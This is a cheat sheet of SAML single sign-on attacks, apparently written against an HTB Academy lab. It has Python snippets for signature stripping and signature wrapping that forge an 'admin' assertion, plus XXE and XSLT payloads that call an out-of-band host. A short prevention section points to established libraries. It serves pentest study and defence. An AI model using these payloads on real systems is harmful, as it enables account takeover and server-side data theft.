# SAML Attacks

SAML 2.0 is XML-based SSO. The Identity Provider (IdP) authenticates the user and issues a digitally signed XML assertion; the Service Provider (SP) trusts that assertion. Every attack targets the gap between what is signed and what the SP actually reads.

---

## Flow

1. User hits the SP, which redirects to the IdP with a `samlp:AuthnRequest`.
2. User authenticates at the IdP.
3. IdP returns a signed `saml:Assertion` (NameID, AttributeStatement with name/email/id); the browser POSTs it to the SP's ACS endpoint.
4. SP verifies the signature and reads the attributes.

---

## Decode / Encode

```sh
echo 'SAMLResponse' | base64 -d        # POST binding: plain base64
# Redirect binding: base64 + raw DEFLATE
echo 'SAMLRequest' | python3 -c "import sys,base64,zlib,urllib.parse as u;print(zlib.decompressobj(-15).decompress(base64.b64decode(u.unquote_plus(sys.stdin.read().strip())+'==')).decode())"
```

The response arrives URL-encoded then base64 in the `SAMLResponse` POST parameter. Re-encode (base64, then URL-encode) before sending it back.

---

## Signature Exclusion

SP only verifies a signature when one is present, and accepts the response if there is none. Strip every `ds:Signature` element, then edit the attributes.

```python
xml = re.sub(r'<ds:Signature\b.*?</ds:Signature>', '', xml, flags=re.DOTALL)
xml = re.sub(r'(Name="name"[^>]*>\s*<saml:AttributeValue[^>]*>)[^<]*',  r'\g<1>admin', xml)
xml = re.sub(r'(Name="email"[^>]*>\s*<saml:AttributeValue[^>]*>)[^<]*', r'\g<1>admin@academy.htb', xml)
```

A response may carry multiple `ds:Signature` nodes (response and assertion), remove all of them.

---

## Signature Wrapping (XSW)

SP requires a valid signature. Keep the original signed assertion byte-for-byte and inject a forged unsigned assertion as a sibling before it. It works when:

- the signature-check logic finds the assertion via the `ds:Reference` ID and verifies only that, with no count check, and
- the application logic reads the first assertion in the response.

The signed assertion still verifies (unchanged, still present), but the app reads our injected one.

```python
signed = re.search(r'<saml:Assertion\b.*?</saml:Assertion>', xml, re.DOTALL).group(0)   # exact bytes
forged = re.sub(r'<ds:Signature\b.*?</ds:Signature>', '', signed, flags=re.DOTALL)      # drop its sig
forged = re.sub(r'(<saml:Assertion\b[^>]*\bID=")[^"]+', r'\g<1>_evil', forged, count=1) # distinct ID
forged = forged.replace('>htb-stdnt<', '>admin<').replace('>htb-stdnt@academy.htb<', '>admin@academy.htb<')
xsw = xml.replace(signed, forged + signed)   # forged FIRST, signed assertion untouched
```

Never reformat or pretty-print the signed assertion, that breaks its exclusive-c14n digest. Verify the digest still matches `DigestValue` before sending:

```python
a.remove(a.find('./ds:Signature', ns))   # enveloped-signature transform
calc = base64.b64encode(hashlib.sha256(etree.tostring(a, method='c14n', exclusive=True)).digest()).decode()
```

Signature position varies: enveloped (sig inside the signed node), enveloping (sig wraps it), detached (sibling). Combined with what is signed (response vs assertion), this gives the 8 XSW variants SAML Raider offers.

---

## Additional (XML parser flaws)

XXE, if the SP's XML parser loads external entities. Prepend before `samlp:Response`, usually blind (confirm with an OOB connection):

```xml
<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://172.17.0.1:8000"> %xxe; ]>
```

XSLT server-side injection:

```xml
<?xml version="1.0" encoding="utf-8"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/"><xsl:copy-of select="document('http://172.17.0.1:8000/')"/></xsl:template>
</xsl:stylesheet>
```

If the standalone payload is rejected, inject it into a `ds:Transform` node inside an otherwise valid response.

---

## Tools

SAML Raider (Burp extension): Remove Signatures, XXE / XSLT, all 8 signature-wrapping variants, with automatic re-encoding. Also samltool.com/decode.php.

---

## Prevention

Use an up-to-date, established SAML library for both signature verification and attribute extraction, do not hand-roll it. See the OWASP SAML Security Cheat Sheet.
